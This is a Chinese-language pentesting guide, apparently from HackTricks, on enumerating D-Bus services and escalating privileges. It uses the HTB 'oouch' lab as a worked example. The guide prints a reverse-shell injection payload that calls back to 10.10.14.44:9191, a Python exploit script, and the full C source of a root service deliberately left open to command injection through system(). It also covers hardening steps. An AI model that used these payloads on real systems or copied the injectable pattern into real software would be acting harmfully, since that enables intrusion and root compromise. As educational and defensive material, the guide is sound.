# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>D-Bus 枚举与命令注入权限提升

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**图形界面枚举**

D-Bus 在 Ubuntu 桌面环境中用作进程间通信（IPC）中介。在 Ubuntu 上，可以观察到多个消息总线同时运行：系统总线主要由**特权服务用于公开与整个系统相关的服务**；每个已登录用户还各自拥有一个会话总线， 用于公开仅与该用户相关的服务。本文主要关注系统总线，因为它与以更高权限（例如 root）运行的服务相关，而我们的目标是提升权限。需要注意的是，D-Bus 架构为每个会话总线配置了一个“路由器”，它会根据客户端为其希望通信的服务指定的地址，将客户端消息转发到相应服务。<sup>[[1]](#references)</sup>

D-Bus 上的服务由其公开的**对象**和**接口**定义。对象类似于标准面向对象编程语言中的类实例，每个实例都由一个**对象路径**唯一标识。此路径类似于文件系统路径，用于唯一标识服务公开的每个对象。研究中一个重要的接口是 **org.freedesktop.DBus.Introspectable**，它只有一个方法：Introspect。此方法会返回对象所支持的方法、信号和属性的 XML 表示；这里重点关注方法，省略属性和信号。

为了与 D-Bus 接口通信，我们使用了两种工具：一个名为 **gdbus** 的命令行工具，便于在脚本中调用 D-Bus 公开的方法；以及 [**D-Feet**](https://wiki.gnome.org/Apps/DFeet)， 这是一款基于 Python 的图形界面工具，用于枚举各总线上可用的服务，并显示每个服务包含的对象。

```bash
sudo apt-get install d-feet
```

如果你要检查**会话总线**，请先确认当前地址：

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

第一张图显示了在 D-Bus 系统总线上注册的服务；选择 System Bus 按钮后，特别标出了 **org.debin.apt**。D-Feet 会查询该服务中的对象，并显示所选对象的接口、方法、属性和信号，如第二张图所示。每个方法的签名也会详细显示。

一个值得注意的功能是显示服务的**进程 ID（pid）** 和**命令行**，这有助于确认服务是否以提升后的权限运行，对研究而言十分重要。

**D-Feet 还支持调用方法**：用户可以将 Python 表达式作为参数输入，D-Feet 会将其转换为 D-Bus 类型后再传递给服务。

不过请注意，**有些方法需要先进行身份验证**才能调用。我们将忽略这些方法，因为我们的目标本来就是在没有凭据的情况下提升权限。

还要注意，有些服务会向另一个名为 org.freedeskto.PolicyKit1 的 D-Bus 服务查询是否允许用户执行某些操作。

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**命令行枚举**

### <span class="translation-source-anchor" id="list-service-objects"></span>列出服务对象

可以使用以下命令列出已打开的 D-Bus 接口：

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

标记为 **`(activatable)`** 的服务尤其值得关注，因为它们**尚未运行**，但总线请求可以按需启动它们。不要只看 `busctl list`；还要将这些名称映射到它们会执行的实际二进制文件。

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

这样很快就能查明可激活名称对应的 `Exec=` 路径会以什么身份启动。如果二进制文件或其执行链的保护较弱，非活动服务仍可能成为权限提升途径。

对于具有特权的 USB 映像写入服务，应将其系统总线名称与其映像写入操作的**有效**策略关联起来。旧版供应商规则可能会向管理 Unix 组授予 `ResultActive=yes`，且无需输入密码；请确认当前帐户属于该组、会话处于活动状态、规则确实已加载且未被覆盖， 并确认已安装的辅助程序仍接受调用方指定的源路径和目标路径。仅凭服务描述文件或旧版软件包，无法证明可以任意访问文件。缺少激活描述文件，也不能排除服务已经在运行。检查固定策略文件和服务文件，但不要调用映像写入方法；参见[原始服务分析](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)。

#### <span class="translation-source-anchor" id="connections"></span>连接

[摘自维基百科：](https://en.wikipedia.org/wiki/D-Bus)进程与总线建立连接时，总线会为该连接分配一个特殊的总线名称，称为 _唯一连接名称_。此类总线名称不可变——只要连接存在，它们就保证不会改变——更重要的是，在总线的生命周期内，它们不会被重复使用。这意味着，即使同一进程关闭与总线的连接后又新建连接，也不会有其他连接获得这个唯一连接名称。唯一连接名称很容易识别，因为它们以冒号开头，而冒号在其他情况下是禁止使用的。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>服务对象信息

然后，你可以通过以下方式获取有关接口的一些信息：

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

还要将总线名称与其 `systemd` 单元和可执行文件路径关联起来：

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

这回答了权限提升过程中最重要的实际问题：**如果方法调用成功，实际执行操作的会是哪一个二进制文件和单元？**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>列出服务对象的接口

你需要具备足够的权限。

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>检查服务对象的接口

请注意，在此示例中，选择的是使用 `tree` 参数发现的最新接口（_见上一节_）：

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

请注意接口 `htb.oouch.Block` 的方法 `.Block`（也就是我们感兴趣的方法）。其他列中的“s”可能表示它需要一个字符串。

在尝试任何危险操作之前，先验证一个**以读取为主**或其他低风险的方法。这样可以清楚地区分三种情况：语法错误、可访问但被拒绝，或可访问且获准。

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>将 D-Bus 方法与策略和操作关联起来

内省可以告诉你能调用**什么**，但不会告诉你调用**为何**会被允许或拒绝。要进行实际的提权排查，通常需要同时检查**三个层面**：

1. **激活元数据**（`.service` 文件或 `SystemdService=`），以了解实际运行的二进制文件和单元。
2. **D-Bus XML 策略**（`/etc/dbus-1/system.d/`、`/usr/share/dbus-1/system.d/`），以了解谁可以`own`、`send_destination`或`receive_sender`。
3. **Polkit 操作文件**（`/usr/share/polkit-1/actions/*.policy`），以了解默认授权模型（`allow_active`、`allow_inactive`、`auth_admin`、`auth_self`、`org.freedesktop.policykit.imply`）。

实用命令：

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**不要**假定 D-Bus 方法与 Polkit 操作一一对应。同一个方法可能会根据被修改的对象或运行时上下文选择不同的操作。因此，实际工作流程是：

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose`，并 grep 相关的 `.policy` 文件
3. 使用 `busctl call`、`gdbus call` 或 `dbusmap --enable-probes --null-agent` 进行低风险的实时探测

代理服务或兼容性服务需要格外留意。一个**以 root 身份运行的代理**通过自己预先建立的连接将请求转发给另一个 D-Bus 服务时，可能会意外导致后端将每个 请求都视为来自 UID 0，除非重新验证原始调用方的身份。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>监控/捕获接口

拥有足够的权限（仅有 `send_destination` 和 `receive_sender` 权限还不够）后，你就可以**监控 D-Bus 通信**。

要**监控**一次**通信**，你需要成为**root。** 如果以 root 身份操作仍遇到问题，请查看 [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) 以及 [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> 如果你知道如何配置 D-Bus 配置文件来**允许非 root 用户嗅探**通信，请**联系我**!

监控方式：

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

在以下示例中，接口 `htb.oouch.Block`受到监控，并且**消息“**_**lalalalal**_**”通过通信故障发送**：

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

你可以使用 `capture` 代替 `monitor`，将结果保存为 Wireshark 可以打开的 **pcapng** 文件：

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>过滤所有杂音 <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

如果总线上信息太多，可以像这样传入匹配规则：

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

可以指定多条规则。如果消息匹配 _任意_ 一条规则，就会打印该消息。例如：

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

有关匹配规则语法的更多信息，请参阅 [D-Bus 文档](http://dbus.freedesktop.org/doc/dbus-specification.html)。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>更多

`busctl` 还有更多选项，[**在此查看全部选项**](https://www.freedesktop.org/software/systemd/man/busctl.html)。

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**易受攻击的场景**

作为 HTB 主机“oouch”中的用户 **qtc**，你可以找到一个位于 _/etc/dbus-1/system.d/htb.oouch.Block.conf_ 的**意外 D-Bus 配置文件**：

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

从之前的配置可以看出，**你需要是用户 `root` 或 `www-data`，才能通过此 D-BUS 通信发送和接收信息**。

作为 Docker 容器 **aeb4525789d8** 中的用户 **qtc**，你可以在文件 _/code/oouch/routes.py._ 中找到一些与 D-Bus 相关的代码。以下是其中值得关注的代码：

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

可以看到，它正在**连接到一个 D-Bus 接口**，并将“client_ip”发送给 **“Block”函数**。

在 D-Bus 连接的另一端，有一个正在运行的 C 编译二进制程序。这段代码会在 D-Bus 连接中**监听** **IP 地址，并调用 `system` 函数执行 iptables 来屏蔽给定的 IP 地址**。\
**这里故意让对 `system` 的调用存在命令注入漏洞**，因此，像下面这样的有效载荷会创建一个反向 Shell：`;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>利用它

本页末尾提供了**完整的 D-Bus 应用程序 C 代码**。在代码的第 91 至 97 行之间，你可以找到 **`D-Bus object path`** **和 `interface name`** 的**注册**方式。发送信息到 D-Bus 连接时需要用到这些信息：

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

此外，在第 57 行可以看到，为此 D-Bus 通信**注册的唯一方法**名为 `Block`(_**因此，在下一节中，有效载荷将发送到服务对象 `htb.oouch.Block`、接口 `/htb/oouch/Block`，以及方法名 `Block`**_)：

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

以下 Python 代码会通过 `block_iface.Block(runme)` 将有效载荷发送到 D-Bus 连接中的 `Block` 方法（_注意，这段代码摘自前面的代码片段_）：

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl 和 dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` 是一种用于向“消息总线”发送消息的工具。
- 消息总线——一种帮助系统轻松实现应用程序间通信的软件。它与消息队列（消息按顺序排列）有关，但消息总线采用订阅模式发送消息，而且速度很快。
- “-system”标记用于说明这是系统消息，而不是会话消息（默认情况）。
- “–print-reply”标记用于以适当的格式输出消息，并以人类可读的形式接收任何回复。
- “–dest=Dbus-Interface-Block”是 Dbus 接口的地址。
- “–string:”表示要发送到接口的消息类型。发送消息有多种格式，例如 double、bytes、booleans、int 和 objpath。由此可见，当我们想向 D-Bus 接口发送文件路径时，“对象路径”就很有用。在这种情况下，我们可以使用特殊文件（FIFO），以文件名的形式向接口传递命令。“string:;”——这会再次调用对象路径，我们在其中放置 FIFO 反向 Shell 文件/命令。

_请注意，在 `htb.oouch.Block.Block` 中，第一部分（`htb.oouch.Block`）指的是服务对象，最后一部分（`.Block`）指的是方法名称。_

### <span class="translation-source-anchor" id="c-code"></span>C 代码

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>自动化枚举辅助工具（2023—2025）

手动使用 `busctl`/`gdbus` 枚举庞大的 D-Bus 攻击面，很快就会变得令人头疼。过去几年发布的两款小型 FOSS 实用工具，可以在红队行动或 CTF 活动中加快工作进度：

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap（“D-Bus 的 Nmap”）
* 作者：@taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* 用 C 编写；这是一个小于 50 kB 的单个静态二进制文件，可遍历每个对象路径，获取 `Introspect` XML，并将其映射到所属的 PID/UID。<sup>[[5]](#references)</sup>
* 实用选项：
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* 该工具会用 `!` 标记未受保护的知名名称，从而立即揭示可被你*控制*（接管）的服务，或可从非特权 Shell 访问的方法调用。

### uptux.py
* 作者：@initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* 仅使用 Python 编写的脚本，用于查找 systemd 单元中的*可写*路径**以及**权限过于宽松的 D-Bus 策略文件（例如 `send_destination="*"`）。<sup>[[6]](#references)</sup>
* 快速用法：
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* D-Bus 模块会搜索以下目录，并标出任何可被普通用户伪装或劫持的服务：
  * `/etc/dbus-1/system.d/` 和 `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/`（供应商覆盖配置）

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>值得关注的 D-Bus 权限提升漏洞（2024—2025）

关注近期公布的 CVE，有助于发现自定义代码中类似的不安全模式。近期有两个很好的例子：<sup>[[2]](#references)[[3]](#references)</sup>

| 年份 | CVE | 组件 | 根本原因 | 攻防经验 |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | 以 root 身份运行的服务暴露了一个 D-Bus 接口，不具备特权的用户可以重新配置该接口，包括加载攻击者控制的宏行为。 | 如果守护进程在系统总线上暴露了**设备/配置文件/配置管理**功能，请将可写配置和宏功能视为代码执行原语，而不只是“设置”。 |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | 以 root 身份运行的兼容性代理会将请求转发给后端服务，却不保留原始调用方的安全上下文，因此后端会将代理视为 UID 0。 | 应将**代理 / 桥接 / 兼容性** D-Bus 服务视为一类独立的漏洞：如果它们会转发特权调用，请验证调用方的 UID/Polkit 上下文如何传递到后端。 |

需要留意的模式：
1. 服务**以 root 身份在系统总线上运行**。
2. 要么**没有授权检查**，要么检查针对的是**错误的主体**。
3. 可访问的方法最终会更改系统状态：安装软件包、更改用户/组、修改引导加载程序配置、更新设备配置文件、写入文件或直接执行命令。

使用 `dbusmap --enable-probes` 或手动执行 `busctl call` 来确认某个方法是否可访问，然后检查服务的策略 XML 和 Polkit 操作，以了解实际授权的是**哪个主体**。

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>快速加固与检测措施

* 搜索对所有用户可写或开放*发送/接收*权限的策略：
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* 对危险方法要求使用 Polkit——即使是 *root* 代理，也应将*调用方*的 PID 传递给 `polkit_authority_check_authorization_sync()`，而不是传递自身的 PID。
* 降低长期运行的辅助进程的权限（连接到总线后，使用 `sd_pid_get_owner_uid()` 切换命名空间）。
* 如果无法移除某项服务，至少将其*限制*在专用 Unix 组内，并在其 XML 策略中限制访问。
* 蓝队：使用 `busctl capture > /var/log/dbus_$(date +%F).pcapng` 捕获系统总线，并将其导入 Wireshark 进行异常检测。

---

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Ubuntu 桌面版 USBCreator D-Bus 权限提升](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752：D-Bus 服务允许任意非特权用户进行配置](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy：Deepin D-Bus 代理服务中的身份验证绕过（CVE-2025-23222）](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - 维基百科](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - “D-Bus 版 Nmap”](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - D-Bus 文档](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
